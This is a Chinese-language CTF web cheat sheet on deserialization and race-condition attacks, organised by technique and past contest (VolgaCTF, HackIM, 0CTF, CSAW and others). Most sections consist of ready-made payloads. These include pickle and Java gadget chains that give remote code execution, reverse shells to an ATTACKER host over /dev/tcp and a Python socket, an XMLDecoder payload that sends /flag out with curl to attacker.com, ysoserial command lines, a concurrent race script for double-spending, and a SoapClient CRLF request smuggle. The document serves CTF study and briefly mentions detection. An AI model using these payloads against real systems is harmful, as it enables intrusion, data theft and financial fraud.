# CTF Web - 反序列化与执行攻击

关于核心注入攻击（SQLi、SSTI、SSRF、XXE、命令注入），参见 [server-side.md](server-side.md)。

## 目录
- [Java 反序列化（ysoserial）](#java-deserialization-ysoserial)
- [Python Pickle 反序列化](#python-pickle-deserialization)
- [竞态条件（Time-of-Check to Time-of-Use）](#race-conditions-time-of-check-to-time-of-use)
- [通过剥离 STOP 操作码实现 Pickle 串联（VolgaCTF 2013）](#pickle-chaining-via-stop-opcode-stripping-volgactf-2013)
- [Java XMLDecoder 反序列化 RCE（HackIM 2016）](#java-xmldecoder-deserialization-rce-hackim-2016)
- [.NET JSON TypeNameHandling 反序列化（DefCamp 2017）](#net-json-typenamehandling-deserialization-defcamp-2017)
- [通过过滤器单词膨胀操纵 PHP 序列化长度（0CTF 2016）](#php-serialization-length-manipulation-via-filter-word-expansion-0ctf-2016)
- [通过 __call() 反序列化实现 PHP SoapClient CRLF SSRF（N1CTF 2018）](#php-soapclient-crlf-ssrf-via-__call-deserialization-n1ctf-2018)
- [Java TiedMapEntry + LazyMap + 反射 HashMap 补丁（Trend Micro 2018）](#java-tiedmapentry--lazymap--reflection-hashmap-patch-trend-micro-2018)
- [Werkzeug SecureCookie 在 SECRET_KEY 泄露后的 Pickle RCE（CSAW 2018 Finals）](#werkzeug-securecookie-pickle-rce-after-secret_key-leak-csaw-2018-finals)
- [PHP unserialize + 双重 URL 编码 curl LFI（FireShell CTF 2019）](#php-unserialize--double-url-encoding-curl-lfi-fireshell-ctf-2019)
- [包裹在 ROT13(Base64) 中的 Python Pickle RCE（TAMUctf 2019）](#python-pickle-rce-wrapped-in-rot13base64-tamuctf-2019)

---

## Java 反序列化（ysoserial）

**模式：** Java 应用对不可信输入使用 `ObjectInputStream.readObject()`。序列化 Java 对象出现在 cookie、POST body 或 ViewState 中（base64 编码，以 `rO0AB` 或十六进制 `aced0005` 开头）。

**检测：**
- 对可疑数据块进行 Base64 解码——Java 序列化数据以魔数字节 `AC ED 00 05` 开头
- 在源码中搜索 `ObjectInputStream`、`readObject`、`readUnshared`
- Content-Type 为 `application/x-java-serialized-object`
- Burp 扩展：Java Deserialization Scanner

**关键洞察：** 反序列化会触发 classpath 上各类的 `readObject()` 方法中的代码。如果存在“gadget 链”（一系列类，其 `readObject` → 方法调用最终导致任意代码执行），攻击者无需上传代码即可获得 RCE。

```bash
# Generate payloads with ysoserial
java -jar ysoserial.jar CommonsCollections1 'id' | base64
java -jar ysoserial.jar CommonsCollections6 'cat /flag.txt' > payload.ser

# Common gadget chains (try in order):
# CommonsCollections1-7 (Apache Commons Collections)
# CommonsBeanutils1 (Apache Commons BeanUtils)
# URLDNS (no execution — DNS callback for blind detection)
# JRMPClient (triggers JRMP connection)
# Spring1/Spring2 (Spring Framework)

# Blind detection via DNS callback (no RCE needed):
java -jar ysoserial.jar URLDNS 'http://attacker.burpcollaborator.net' | base64

# Send payload
curl -X POST http://target/api -H 'Content-Type: application/x-java-serialized-object' \
  --data-binary @payload.ser
```

**绕过过滤器：**
- 如果 `ObjectInputStream` 子类对特定类设置了黑名单，尝试其他链
- `ysoserial-modified` 和 `GadgetProbe` 可枚举可用的 gadget 类
- JNDI 注入（Java Naming and Directory Interface）：`java -jar ysoserial.jar JRMPClient 'attacker:1099'` + `marshalsec` JNDI 服务器
- 对于 Java 17+（模块系统限制）：转而寻找应用特有的 gadget 或 Jackson/Fastjson 反序列化

---

## Python Pickle 反序列化

**模式：** Python 应用使用 `pickle.loads()`、`pickle.load()` 或 `shelve` 反序列化不可信数据。常见于 Flask/Django 会话 cookie、缓存对象、ML 模型文件（`.pkl`）、Redis 中存储的对象。

**检测：**
- 包含 `\x80\x04\x95`（pickle 协议 4）或 `\x80\x05\x95`（协议 5）的 Base64 数据块
- 源码：`pickle.loads()`、`pickle.load()`、`_pickle`、`shelve.open()`、`joblib.load()`、`torch.load()`
- 使用 `pickle` 序列化器的 Flask 会话（而非默认的 `json`）

**关键洞察：** Python 的 `pickle.loads()` 会对反序列化的对象调用 `__reduce__()`，其可返回 `(os.system, ('command',))` —— 立即 RCE。反序列化不可信 pickle 数据不存在任何安全的方式。

```python
import pickle, base64, os

class RCE:
    def __reduce__(self):
        return (os.system, ('cat /flag.txt',))

payload = base64.b64encode(pickle.dumps(RCE())).decode()
print(payload)

# For reverse shell:
class RevShell:
    def __reduce__(self):
        return (os.system, ('bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"',))

# Using exec for multi-line payloads:
class ExecRCE:
    def __reduce__(self):
        return (exec, ('import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])',))
```

**绕过受限的 unpickler：**
- `RestrictedUnpickler` 可能将特定模块列入允许列表——通过允许的类进行串联
- 如果允许 `builtins`：`(__builtins__.__import__, ('os',))` 然后串联 `.system()`
- YAML 反序列化（`yaml.load()` 不带 `Loader=SafeLoader`）通过 `!!python/object/apply:os.system` 有类似的 RCE
- NumPy `.npy`/`.npz` 文件：`numpy.load(allow_pickle=True)` 会触发 pickle

---

## 竞态条件（Time-of-Check to Time-of-Use）

**模式：** 服务器先检查某个条件（余额、注册唯一性、优惠券有效性），然后在独立步骤中执行操作。检查与操作之间的并发请求可绕过校验。

**关键洞察：** 同时发送相同的请求。服务器会为所有这些请求读取“修改前”状态，然后应用所有更改——每个请求看到的都是未修改前的状态。

```python
import asyncio, aiohttp

async def race(url, data, headers, n=20):
    """Send n identical requests simultaneously"""
    async with aiohttp.ClientSession() as session:
        tasks = [session.post(url, json=data, headers=headers) for _ in range(n)]
        responses = await asyncio.gather(*tasks)
        for r in responses:
            print(r.status, await r.text())

asyncio.run(race('http://target/api/transfer',
    {'to': 'attacker', 'amount': 1000},
    {'Cookie': 'session=...'},
    n=50))
```

**常见 CTF 竞态条件目标：**
- **双重花费 / 余额绕过：** 转账或购买端点检查 `if balance >= amount` → 发送 50 个并发转账，全部看到原始余额
- **优惠券/兑换码复用：** 一次性兑换码先校验再标记已使用 → 在标记前同时兑换
- **注册唯一性：** `if not user_exists(name)` → 并发注册相同用户名，一个覆盖另一个（管理员账号接管）
- **文件上传 + 使用：** 上传文件，服务器校验后移动 → 在上传与校验之间（或校验与删除之间）访问文件

```bash
# Turbo Intruder (Burp) — most reliable for precise timing
# Or use curl with GNU parallel:
seq 50 | parallel -j50 curl -s -X POST http://target/api/redeem \
  -H 'Cookie: session=TOKEN' -d 'code=SINGLE_USE_CODE'
```

**源码中的检测点：**
- 无锁/无事务的非原子先读后写模式
- `SELECT ... UPDATE` 而不带 `FOR UPDATE` 或可串行化隔离级别
- 文件操作：先 `if os.path.exists()` 再 `open()`（经典 TOCTOU）
- Redis 先 `GET` 再 `SET` 而不使用 `WATCH`/`MULTI`

---

## 通过剥离 STOP 操作码实现 Pickle 串联（VolgaCTF 2013）

**模式：** 在单次 `pickle.loads()` 调用中，通过从第一个 payload 中剥离 STOP 操作码（`\x2e`）并拼接第二个 payload 来串联多个 pickle 操作。

**关键洞察：** pickle 虚拟机顺序执行指令。移除第一个序列化对象的 STOP 操作码会使反序列化器继续执行第二个 payload 的 `__reduce__` 调用。结合用 `os.dup2()` 将 stdout 重定向到 socket FD，即可通过网络捕获 `os.system()` 的输出。

```python
import pickle, os

class Redirect:
    def __reduce__(self):
        return (os.dup2, (5, 1))  # Redirect stdout to socket fd 5

class Execute:
    def __reduce__(self):
        return (os.system, ('cat /flag.txt',))

# Strip STOP opcode from first payload, concatenate second
payload = pickle.dumps(Redirect())[:-1] + pickle.dumps(Execute())
```

**使用场景：** 命令输出未返回的远程 pickle 反序列化。先串联 `dup2` 将 stdout/stderr 重定向到 socket，再执行命令。

---

## Java XMLDecoder 反序列化 RCE（HackIM 2016）

Java 的 `XMLDecoder` 会根据 XML 输入自动实例化类并调用方法。构造 XML 以执行任意命令：

```xml
<object class="java.lang.Runtime" method="getRuntime">
  <void method="exec">
    <array class="java.lang.String" length="3">
      <void index="0"><string>/bin/sh</string></void>
      <void index="1"><string>-c</string></void>
      <void index="2"><string>curl attacker.com/?c=$(cat /flag)</string></void>
    </array>
  </void>
</object>
```

**关键洞察：** 与二进制 Java 反序列化不同，XMLDecoder 提供了一条基于文本、无需 gadget 的 RCE 路径——不需要 gadget 链。

---

## .NET JSON TypeNameHandling 反序列化（DefCamp 2017）

**模式：** 使用 `TypeNameHandling.All` 或 `TypeNameHandling.Objects` 的 Json.NET（Newtonsoft.Json）会反序列化 `$type` 字段以实例化任意类。通过注入指向已加载程序集中特权类的 `$type` 值，攻击者可以执行任意代码或访问受保护的功能。

```csharp
// Vulnerable server-side code:
var settings = new JsonSerializerSettings {
    TypeNameHandling = TypeNameHandling.All  // UNSAFE: deserializes $type field
};
var obj = JsonConvert.DeserializeObject(userInput, settings);
```

```json
// Basic injection — instantiate a class with a dangerous constructor/property:
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System",
    "StartInfo": {
      "$type": "System.Diagnostics.ProcessStartInfo, System",
      "FileName": "cmd.exe",
      "Arguments": "/c calc.exe"
    }
  }
}
```

```json
// Simpler: inject a custom application class to escalate privileges:
{
  "$type": "MyApp.Models.AdminCommand, MyApp",
  "Action": "ReadFlag",
  "TargetPath": "/flag.txt"
}
```

```python
import requests, json

# Target: endpoint deserializing JSON with TypeNameHandling.All
payload = {
    "$type": "MyApp.Commands.ExecuteCommand, MyApp",
    "Command": "cat /flag"
}

r = requests.post("http://target/api/process",
                  json=payload,
                  headers={"Content-Type": "application/json"})
print(r.text)
```

**用于 RCE 的 gadget 链（ysoserial.net）：**
```bash
# Generate Json.NET payload with ysoserial.net:
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe"
# Common gadgets: ObjectDataProvider, WindowsIdentity, ActivitySurrogateSelector
```

**检测：** .NET/ASP.NET 应用、JSON 请求。在 API 响应中寻找 `$type`（如果服务器也用 TypeNameHandling 序列化）。检查错误消息中是否有 Newtonsoft.Json 堆栈跟踪。

**关键洞察：** Json.NET 中的 `$type` 可以实例化已加载程序集中的任何类。任何具有危险构造函数、隐式转换或可触发副作用的可设置属性的类都会成为攻击面。使用 `ysoserial.net` 枚举已知 gadget 链。防御：使用 `TypeNameHandling.None`（默认值）和自定义 `ISerializationBinder` 允许列表。

---

## 通过过滤器单词膨胀操纵 PHP 序列化长度（0CTF 2016）

**模式：** 序列化后的字符串过滤器将 "where"（5 个字符）替换为 "hacker"（6 个字符），在序列化字符串中造成长度不匹配。序列化的长度字段声明为 N 字节，但膨胀后实际字符串更长，导致 PHP 反序列化器读越过预期边界，并将攻击者控制的数据解析为序列化字段。

```php
// The target payload to inject as a serialized field:
$payload = '";}s:5:"photo";s:10:"config.php";}';
// Repeat "where" enough times so the expansion (5->6 per word) overflows
// by exactly strlen($payload) bytes:
$_POST['nickname[]'] = str_repeat("where", strlen($payload)) . $payload;
```

**工作原理：**
1. 应用将用户输入序列化为 `s:170:"wherewhere...PAYLOAD";`
2. 过滤器将每个 "where"（5）替换为 "hacker"（6），每次出现增加 1 字节
3. 替换后，实际字符串长于序列化长度字段
4. PHP 反序列化器恰好读取 `s:170:` 字节，在字符串中途停止，并将注入的 `";}s:5:"photo";s:10:"config.php";}` 视为下一个序列化字段

**关键洞察：** 任何序列化后的字符串膨胀或收缩都会造成可利用的长度不匹配，用于对象注入。留意在 `serialize()` 之后、存储/`unserialize()` 之前应用的单词过滤、审查或净化。

---

### 通过 __call() 反序列化实现 PHP SoapClient CRLF SSRF（N1CTF 2018）

**模式：** 当 PHP 反序列化一个 `SoapClient` 对象并对其调用不存在的方法时，`__call()` 魔术方法会触发一个 HTTP 请求。`uri` 参数中的 CRLF 注入允许向 localhost 构造任意 HTTP 请求（SSRF）。这会将任何反序列化汇聚点 + 方法调用变成一个完整的 SSRF 原语。

**工作原理：**
1. 攻击者构造一个序列化 `SoapClient`，其中 `uri` 参数带有 CRLF 注入
2. 应用反序列化该对象（通过 `unserialize()`、会话处理器或其他反序列化汇聚点）
3. 当对反序列化对象调用任何未定义方法时，`__call()` 被触发
4. `SoapClient` 向 `location` 发送 HTTP 请求，其中精心构造的 `uri` 包含注入的头部和 body

```php
$p = array(
    'uri' => "http://127.0.0.1/\r\nContent-Length:0\r\n\r\nPOST /index.php?action=login HTTP/1.1\r\nHost: 127.0.0.1\r\nCookie: PHPSESSID=XXX\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\nusername=admin&password=nu1ladmin&code=XXX\r\n\r\nPOST /foo\r\n",
    'location' => 'http://127.0.0.1/'
);
$soap = new SoapClient(null, $p);
// When getcountry() called on deserialized object -> triggers __call() -> sends crafted HTTP
```

```python
import requests

# Generate the serialized SoapClient payload
# The CRLF in uri smuggles a complete second HTTP request
php_serialize_script = '''
<?php
$target = "http://127.0.0.1/";
$post_body = "username=admin&password=nu1ladmin&code=XXX";
$headers = array(
    'X-Forwarded-For: 127.0.0.1',
    'Cookie: PHPSESSID=target_session_id'
);
$payload = array(
    'uri' => "http://127.0.0.1/\\r\\nContent-Length:0\\r\\n\\r\\nPOST /index.php?action=login HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\n" . implode("\\r\\n", $headers) . "\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: " . strlen($post_body) . "\\r\\n\\r\\n" . $post_body . "\\r\\n\\r\\nPOST /foo\\r\\n",
    'location' => $target
);
echo serialize(new SoapClient(null, $payload));
?>
'''

# The serialized payload is then injected into the deserialization sink
# e.g., via session manipulation, cookie injection, or POST parameter
```

**常见触发链：**
```text
unserialize(user_input) → $obj->anyMethod() → SoapClient::__call() → HTTP request
session_start() with custom handler → SoapClient in session → __call() on access
```

**关键洞察：** PHP 的 SoapClient `__call()` 魔术方法在调用任何未定义方法时会触发 HTTP 请求。URI 参数中的 CRLF 注入可夹带完整的 HTTP 请求，从而实现对 localhost 的认证 SSRF。当与其他 PHP 反序列化向量（会话处理器、`phar://` 包装器）结合时尤其强大，因为 `SoapClient` 是无需额外库的内置 PHP 类。留意任何会对反序列化对象调用方法的代码路径。

---

## Java TiedMapEntry + LazyMap + 反射 HashMap 补丁（Trend Micro 2018）

**模式：** 自定义 Java gadget 链，无需任何现成的 ysoserial gadget 即可调用静态方法（`Flag.getFlag()`）。该链使用 `TiedMapEntry` 包装一个 `LazyMap`，其工厂为 `ChainedTransformer(ConstantTransformer(Flag.class), InvokerTransformer("getMethod", ...), InvokerTransformer("invoke", ...))`。由于 LazyMap 会在序列化完成前于 `get()` 时求值其工厂，payload 必须在构建完成*之后*才将 TiedMapEntry 偷渡进父 HashMap——通过反射访问 `HashMap.table` 并直接写入该条目来实现。

```java
// Build the transformer chain (classic Commons Collections)
Transformer[] chain = new Transformer[] {
    new ConstantTransformer(Flag.class),
    new InvokerTransformer("getMethod",
        new Class[]{String.class, Class[].class},
        new Object[]{"getFlag", new Class[0]}),
    new InvokerTransformer("invoke",
        new Class[]{Object.class, Object[].class},
        new Object[]{null, new Object[0]}),
};
Map inner = LazyMap.decorate(new HashMap(), new ChainedTransformer(chain));
TiedMapEntry entry = new TiedMapEntry(inner, "trigger");

// Wrap in HashMap WITHOUT triggering LazyMap resolution:
HashMap<Object, Object> outer = new HashMap<>();
outer.put("placeholder", "x");            // force allocation of table[]
Map.Entry[] table = (Map.Entry[]) Whitebox.getInternalState(outer, "table");
table[0] = new HashMap.Node(0, "payload", entry, null);
Whitebox.setInternalState(outer, "table", table);

// Serialize and send
ByteArrayOutputStream out = new ByteArrayOutputStream();
new ObjectOutputStream(out).writeObject(outer);
byte[] payload = out.toByteArray();
```

**关键洞察：** Commons Collections 的 `LazyMap` + `ChainedTransformer` 原语可以调用任何静态方法，而不仅是 `Runtime.exec`。当 CTF 挑战添加自己的 `Flag.getFlag()` 辅助方法并指望 JVM 强制执行访问控制时，用于 RCE 的同一 gadget 链就能让你直接调用方法。棘手之处在于，在构建 HashMap 时调用 `outer.put(payload, "x")` 会立即解析 LazyMap，从而将 flag 泄露给构建进程——使用反射（来自 PowerMock 的 `Whitebox.setInternalState`，或原生的 `Field.setAccessible(true)`）在 map 以其他方式填充完毕后，将 TiedMapEntry 写入 `HashMap.table`。

**参考：** Trend Micro CTF 2018——Raimund Genes Cup Misc 300，writeup 11293

---

## Werkzeug SecureCookie 在 SECRET_KEY 泄露后的 Pickle RCE（CSAW 2018 Finals）

**模式：** `werkzeug.contrib.securecookie.SecureCookie` 使用 `pickle` 序列化会话数据。一旦 Flask 的 `SECRET_KEY` 泄露（例如通过 SSRF 读取 `/proc/self/environ`），任何 cookie 都能被干净地重新签名，从而在反序列化时触发 `__reduce__` gadget。

```python
import pickle, subprocess
from werkzeug.contrib.securecookie import SecureCookie

class Pwn:
    def __reduce__(self):
        return (subprocess.check_output, (['cat', '/flag.txt'],))

cookie = SecureCookie({'name': Pwn()}, SECRET_KEY).serialize()
# Set Cookie: session=<cookie> and read the flag from the response
```

**关键洞察：** 任何将 `pickle` 与 HMAC 签名 cookie 混用的框架，距离 RCE 只差一次 SECRET_KEY 泄露。Flask 默认的 `itsdangerous` 使用 JSON，但使用 `SecureCookie` 或自定义签名器的旧应用仍然搭载 pickle。

**参考：** CSAW 2018 Finals——NekoCat，writeups 12130、12144

---

## PHP unserialize + 双重 URL 编码 curl LFI（FireShell CTF 2019）

**模式：** 一个 PHP 端点反序列化 `$_GET['gg']`，gadget 的 `__destruct()` 调用 `doit()`，后者 `curl` `$this->url`。黑名单拦截 `.php`/`.txt`/`.html`（通过 `strpos($this->url, $ext)`），但 PHP 会在 `unserialize` 之前对查询字符串解码一次——任何双重 URL 编码的内容（例如用 `%252e` 表示 `.`）会在该次解码后保留为字面量 `%2e`，从而躲过 `strpos` 检查，随后在读取文件之前由 curl 进行第二次解码。

```php
class SHITS {
    private $url    = "file:///var/www/html/config.php";
    private $method = "doit";
    private $addr; private $host; private $name;
}
// Replace '.' with '%252e' AFTER serialize(), then fix the string length.
// "file:///var/www/html/config.php" (31) -> "file:///var/www/html/config%252ephp" (35 bytes on the wire,
// 33 chars after the first decode), so set s:33 in the serialized blob.
print str_replace('.', '%252e', urlencode(serialize(new SHITS)));
```
```http
GET /?gg=O%3A5%3A%22SHITS%22%3A5%3A%7B...s%3A33%3A%22file%3A%2F%2F%2Fvar%2Fwww%2Fhtml%2Fconfig%252ephp%22...%7D
```

**关键洞察：** 如果过滤器在 URL 解码*之前*使用 `strpos`/`preg_match`，而下游消费者会再次解码，那么双重编码的 payload 就能绕过基于文本的黑名单。使用 PHP `unserialize` 时请记住，`s:<len>` 前缀必须匹配 PHP 第一次 URL 解码*之后*的字节数（这里是 33，而非 31 或 35），否则对象会静默反序列化失败。

**参考：** FireShell CTF 2019——Vice，writeup 13221

---

## 包裹在 ROT13(Base64) 中的 Python Pickle RCE（TAMUctf 2019）

**模式：** 备份/恢复端点通过 `pickle` 往返 Python 对象，但将结果编码为 `rot13(base64(pickle.dumps(obj)))` 以混淆格式。该包装并不改变可利用性——在发送 `__reduce__` payload 之前组合其逆变换即可：

```python
import base64, codecs, pickle, subprocess

def make_backup(obj):
    s = base64.b64encode(pickle.dumps(obj)).decode()
    return codecs.encode(s, 'rot-13')

def parse_backup(blob):
    s = codecs.decode(blob, 'rot-13')
    return pickle.loads(base64.b64decode(s))

class RunBinSh:
    def __reduce__(self):
        return (subprocess.Popen, (('/bin/sh',),))

print(make_backup(RunBinSh()))
# -> tNAwp3IvpUWiL2Im... paste into the "Load your backed up list" prompt
```
将输出发送到应用的加载端点；pickle 在反序列化时实例化 `subprocess.Popen(('/bin/sh',))`，随后你就获得一个 shell。

**关键洞察：** ROT13、hex、zlib 或 XOR 等混淆层不会改变 pickle 的威胁模型——只需在发送前组合逆变换。通过对已知值进行往返来识别包装（例如在本地编码空列表，与服务器输出比较）；任何 1:1 的逐字节映射都是替换密码，很容易逆转。

**参考：** TAMUctf 2019——VeggieTales，writeup 13424

---
